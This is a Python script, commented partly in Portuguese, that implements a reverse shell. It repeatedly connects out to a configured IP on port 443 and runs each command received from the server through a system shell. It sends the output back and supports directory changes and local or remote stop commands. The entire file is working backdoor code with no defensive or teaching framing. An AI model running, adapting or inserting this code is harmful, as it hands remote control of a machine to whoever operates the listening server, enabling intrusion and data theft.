import socket
import subprocess
import os
import sys
import threading


class ProcessController:

    def __init__(self):
        self._stop_event = threading.Event()

    @property
    def stopped(self):
        return self._stop_event.is_set()

    def stop(self):
        """Solicita o encerramento do processo."""
        self._stop_event.set()
        print("[STOP] Encerramento solicitado.")

    def wait(self, seconds=1):
        """
        Aguarda o intervalo informado.
        Retorna True se o processo deve continuar.
        Retorna False se recebeu STOP.
        """
        return not self._stop_event.wait(seconds)

    def check_command(self, command):
        """Interpreta o comando local de encerramento."""
        if command.strip().lower() == "/stop":
            self.stop()
            return True
        return False


IP = "192.xx.xxx.xxx"
PORT = 443

controller = ProcessController()


def connect(IP, PORT):
    try:
        c = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        c.settimeout(5)
        c.connect((IP, PORT))
        c.settimeout(2)  # recv com timeout para checar o STOP
        return c
    except Exception as e:
        print(f'Connection Error: {e}')
        return None


def listen(c):
    try:
        while not controller.stopped:
            try:
                raw = c.recv(1024)
            except socket.timeout:
                continue
            if not raw:
                return  # servidor fechou
            data = raw.decode(errors="ignore").strip()
            if not data:
                continue
            if controller.check_command(data):
                return
            if data == "/exit":
                controller.stop()
                return
            cmd(c, data)
    except Exception as e:
        print(f'Listen function Error: {e}')


def cmd(c, data):
    try:
        if data.startswith("cd "):
            os.chdir(data[3:].strip())
            return
        p = subprocess.Popen(
            data,
            shell=True,
            stdin=subprocess.PIPE,
            stderr=subprocess.PIPE,
            stdout=subprocess.PIPE,
        )
        out, err = p.communicate(timeout=30)
        c.send(out + err + b"\n")
    except Exception as e:
        print(f'CMD function error: {e}')


def console():
    """Lê comandos locais no terminal (digite /stop para encerrar)."""
    try:
        while not controller.stopped:
            line = sys.stdin.readline()
            if not line:
                break
            controller.check_command(line)
    except Exception:
        pass


if __name__ == "__main__":
    threading.Thread(target=console, daemon=True).start()

    try:
        while not controller.stopped:
            client = connect(IP, PORT)
            if client:
                try:
                    listen(client)
                finally:
                    try:
                        client.close()
                    except Exception:
                        pass
            if controller.stopped:
                break
            if not controller.wait(0.5):
                break
    except KeyboardInterrupt:
        print('program interromped by the host')
        controller.stop()
    except Exception as error:
        print(f'Main connection {error}')

    print('[EXIT] Processo finalizado.')